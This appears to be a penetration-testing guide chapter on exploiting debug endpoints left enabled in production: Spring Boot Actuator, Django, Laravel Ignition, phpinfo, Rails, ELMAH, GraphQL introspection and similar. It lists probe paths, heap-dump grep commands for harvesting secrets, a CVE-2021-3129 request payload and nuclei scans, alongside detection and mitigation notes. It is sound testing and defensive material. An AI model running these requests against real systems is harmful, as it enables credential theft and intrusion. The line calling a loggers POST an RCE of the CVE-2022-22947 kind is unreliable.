# Debug Endpoint Exploitation

> **OWASP Mapping:** WSTG-CONF-01 — Test Network Infrastructure Configuration
> **OWASP Top 10:** A05:2021 — Security Misconfiguration
> **CWE:** CWE-215 — Insertion of Sensitive Information Into Debugging Code
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

Debug endpoints are development and diagnostic interfaces that frameworks expose for troubleshooting, monitoring, and profiling. When left enabled in production, they provide attackers with deep visibility into application internals -- environment variables containing secrets, heap dumps with in-memory credentials, route mappings revealing hidden functionality, and sometimes direct code execution capabilities.

The impact is rated High because debug endpoints frequently expose credentials, API keys, database connection strings, and internal network topology without requiring authentication. Many frameworks enable these endpoints by default in development, and they persist into production through configuration oversight, infrastructure-as-code template errors, or deliberate choices by developers who underestimate the risk.

Discovery is straightforward: most debug paths follow well-known conventions, making them trivially detectable through wordlist-based content discovery. The detection risk for the attacker is Low because requests to these paths resemble normal HTTP traffic and rarely trigger security alerts.

## Technical Deep-Dive

### Spring Boot Actuator

Spring Boot Actuator is the most commonly exploited debug endpoint suite in enterprise Java applications.

**Default Endpoints (Spring Boot 2.x+):**

```
GET /actuator                    -- Lists all enabled endpoints
GET /actuator/env                -- Environment variables, application.properties
GET /actuator/configprops        -- All configuration properties
GET /actuator/heapdump           -- JVM heap dump (contains in-memory secrets)
GET /actuator/mappings           -- All URL route mappings
GET /actuator/beans              -- All Spring beans and dependencies
GET /actuator/trace              -- Recent HTTP request/response traces
GET /actuator/httptrace          -- HTTP trace (Spring Boot 2.x name)
GET /actuator/loggers            -- Logger configuration (can be modified via POST)
GET /actuator/metrics            -- Application metrics
GET /actuator/info               -- Application info
GET /actuator/health             -- Health check (may include disk space, DB status)
GET /actuator/scheduledtasks     -- Scheduled tasks
GET /actuator/threaddump         -- Thread dump
GET /actuator/conditions         -- Auto-configuration conditions
GET /actuator/shutdown           -- Graceful shutdown (POST, if enabled)
```

**Spring Boot 1.x paths (no /actuator prefix):**
```
GET /env
GET /heapdump
GET /mappings
GET /trace
GET /beans
GET /dump
GET /autoconfig
```

**High-Value Findings from Actuator:**

`/actuator/env` exposes application properties including:
```json
{
  "propertySources": [
    {
      "name": "systemEnvironment",
      "properties": {
        "AWS_ACCESS_KEY_ID": { "value": "AKIA..." },
        "AWS_SECRET_ACCESS_KEY": { "value": "******" },
        "DATABASE_URL": { "value": "postgresql://dbuser:dbpass@10.0.1.50:5432/prod" },
        "SPRING_DATASOURCE_PASSWORD": { "value": "******" }
      }
    }
  ]
}
```

Note: Spring Boot 2.x masks sensitive values with `******`, but `/actuator/heapdump` contains the actual values in memory. Download the heap dump and search with:
```bash
strings heapdump | grep -i password
strings heapdump | grep -i secret
strings heapdump | grep -i aws_
# Or use Eclipse MAT / VisualVM for structured analysis
```

`/actuator/mappings` reveals all controllers and hidden endpoints:
```json
{
  "handler": "com.example.admin.InternalAdminController#resetUser(String)",
  "predicate": "{POST /internal/admin/reset-user}",
  "details": { "requestMappingConditions": { "patterns": ["/internal/admin/reset-user"] } }
}
```

**Exploiting /actuator/loggers for RCE (CVE-2022-22947 pattern):**
```
POST /actuator/loggers/com.example HTTP/1.1
Content-Type: application/json

{"configuredLevel": "DEBUG"}
```

### Django Debug Mode

**Debug Toolbar:**
```
GET /__debug__/                  -- Debug toolbar panel
GET /__debug__/sql/              -- SQL queries executed
GET /__debug__/template/         -- Template rendering details
GET /__debug__/cache/            -- Cache operations
GET /__debug__/signals/          -- Django signals
```

**Django Debug Traceback Pages:**

When `DEBUG = True`, any unhandled exception returns a detailed HTML page containing:
- Full Python traceback with source code context
- Local variables at each frame (may include passwords, tokens)
- Request data (POST parameters, cookies, META)
- Django settings (SECRET_KEY was historically exposed; now masked in recent versions)
- SQL queries executed during the request
- Python path and installed apps

**Triggering Django Debug Pages:**
```
GET /nonexistent-path/           -- 404 page lists all URL patterns
GET /api/users?id[]=1            -- Type error triggers traceback
POST /api/endpoint               -- CSRF token mismatch with DEBUG=True
```

### Laravel Debug Mode (Ignition)

Laravel with `APP_DEBUG=true` uses Ignition error pages:

```
GET /_ignition/health-check      -- Confirms Ignition is active
GET /_ignition/execute-solution   -- May allow code execution (CVE-2021-3129)
```

Ignition error pages expose:
- Full stack trace with source code
- Environment variables (`.env` file contents including `APP_KEY`, database credentials)
- Request details and session data
- Laravel and PHP versions

**CVE-2021-3129 - Ignition RCE:**
```
POST /_ignition/execute-solution HTTP/1.1
Content-Type: application/json

{
  "solution": "Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
  "parameters": {
    "variableName": "username",
    "viewFile": "php://filter/write=convert.base64-decode/resource=../storage/logs/laravel.log"
  }
}
```

### PHP Debug Endpoints

**phpinfo() Pages:**
```
GET /phpinfo.php
GET /info.php
GET /php_info.php
GET /test.php
GET /pi.php
GET /i.php
```

phpinfo() reveals: PHP version, loaded modules, configuration directives (`disable_functions`, `open_basedir`), environment variables, HTTP headers, and server paths.

**Xdebug:**
```
GET /path?XDEBUG_SESSION_START=phpstorm
-- If Xdebug is enabled and accessible, allows remote debugging/code execution
```

### Node.js Debug Endpoints

```
GET /debug
GET /_debugbar
GET /debug/pprof
GET /node_modules/              -- If served statically, reveals dependencies
GET /__webpack_dev_server__     -- Webpack dev server status
GET /sockjs-node/info           -- Webpack HMR websocket info
```

Express application with `morgan` logging in development mode may expose request logs at console endpoints.

### Ruby on Rails Debug

```
GET /rails/info/routes           -- All defined routes
GET /rails/info/properties       -- Rails version, environment, middleware
GET /rails/mailers               -- Preview email templates
GET /rails/conductors/           -- Action Mailbox conductor (if enabled)
```

**Web Console Gem (if enabled in production):**

Rails web-console provides an interactive Ruby console in the browser on error pages, allowing arbitrary code execution.

### ASP.NET Debug Endpoints

```
GET /elmah.axd                   -- Error Log Modules and Handlers
GET /trace.axd                   -- ASP.NET request tracing
GET /glimpse.axd                 -- Glimpse diagnostics
GET /__browserLink               -- Browser Link debugging
```

ELMAH (`/elmah.axd`) shows all application errors with full stack traces, request details, and server variables. Default configuration has no authentication.

`/trace.axd` shows the last N requests with headers, session state, and application state.

### Default Admin Interfaces

```
GET /admin/                      -- Django admin
GET /wp-admin/                   -- WordPress admin
GET /administrator/              -- Joomla admin
GET /manage/                     -- Generic management
GET /console/                    -- H2 database console, WebLogic, etc.
GET /manager/html                -- Tomcat Manager
GET /system/console              -- Apache Felix / OSGi console
GET /jolokia/                    -- JMX over HTTP
GET /jmx-console/                -- JBoss JMX Console
```

### GraphQL Introspection

GraphQL introspection acts as a debug endpoint by exposing the entire API schema:

```
POST /graphql HTTP/1.1
Content-Type: application/json

{"query": "{__schema{types{name,fields{name,type{name}}}}}"}
```

This reveals every type, field, query, mutation, and subscription -- including internal or administrative ones not exposed in documentation.

### Health Check and Metrics Endpoints

**Health Checks Leaking Internal Info:**
```
GET /health
GET /healthz
GET /ready
GET /status
```

Response may include:
```json
{
  "status": "UP",
  "components": {
    "db": { "status": "UP", "details": { "database": "PostgreSQL", "host": "10.0.1.50" } },
    "redis": { "status": "UP", "details": { "host": "redis-prod.internal:6379" } },
    "elasticsearch": { "status": "UP", "details": { "cluster_name": "prod-cluster" } }
  }
}
```

**Prometheus Metrics:**
```
GET /metrics
GET /prometheus
GET /actuator/prometheus
```

Prometheus metrics can reveal: request rates, error rates, JVM internals, custom business metrics (user counts, transaction volumes), and internal service names.

## Detection & Mitigation Awareness

**Burp Suite Techniques:**
- Content Discovery: use built-in and custom wordlists targeting debug paths
- Passive Scanner detects common debug endpoints and information disclosure
- Intruder: fuzz common debug path wordlists against the target
- Use engagement tools > "Find scripts" and "Find comments" for debug references

**Nuclei Templates:**
```bash
nuclei -u https://target.com -t http/exposures/
nuclei -u https://target.com -t http/misconfiguration/
nuclei -u https://target.com -tags actuator,debug,exposure
```

**Content Discovery Wordlists:**
- SecLists: `Discovery/Web-Content/spring-boot.txt`
- SecLists: `Discovery/Web-Content/common.txt`
- SecLists: `Discovery/Web-Content/raft-large-directories.txt`
- Custom actuator/debug wordlist with path variations (`/actuator`, `/manage/actuator`, `/app/actuator`)

**Detection Indicators:**
- Sequential requests to known debug paths from single source
- Access to `/heapdump` or `/env` endpoints in access logs
- Large response sizes from debug endpoints (heap dumps are multi-MB)

**Common Mitigations to Verify:**
- Spring Boot: `management.endpoints.web.exposure.include=health,info` (restrict exposed endpoints)
- Spring Boot: Require authentication for actuator endpoints via Spring Security
- Django: Confirm `DEBUG = False` and `ALLOWED_HOSTS` is set
- Laravel: Confirm `APP_DEBUG=false` in production
- Remove phpinfo() files and test scripts
- Network-level restrictions on debug endpoints (internal IP only)
- Reverse proxy rules blocking known debug paths

## Cross-References

- [Content Discovery](../02-reconnaissance/content-discovery.md) - Finding debug endpoints through directory brute-forcing
- [Attack Surface Identification](../03-mapping-and-analysis/attack-surface-identification.md) - Mapping exposed debug interfaces
- [Verbose Errors](verbose-errors.md) - Debug mode enables verbose error output
- [GraphQL Attacks](../09-api-and-modern-stack/graphql-attacks.md) - GraphQL introspection as debug disclosure

## References

- OWASP Testing Guide: Test Network Infrastructure Configuration (WSTG-CONF-01)
- Spring Boot Actuator Documentation: Endpoints
- CVE-2021-3129: Laravel Ignition Remote Code Execution
- HackTricks: Spring Boot Actuator Exploitation
- Nuclei Templates: HTTP Exposures and Misconfigurations
- Django Deployment Checklist: DEBUG Setting
- ELMAH Documentation: Securing Error Logs
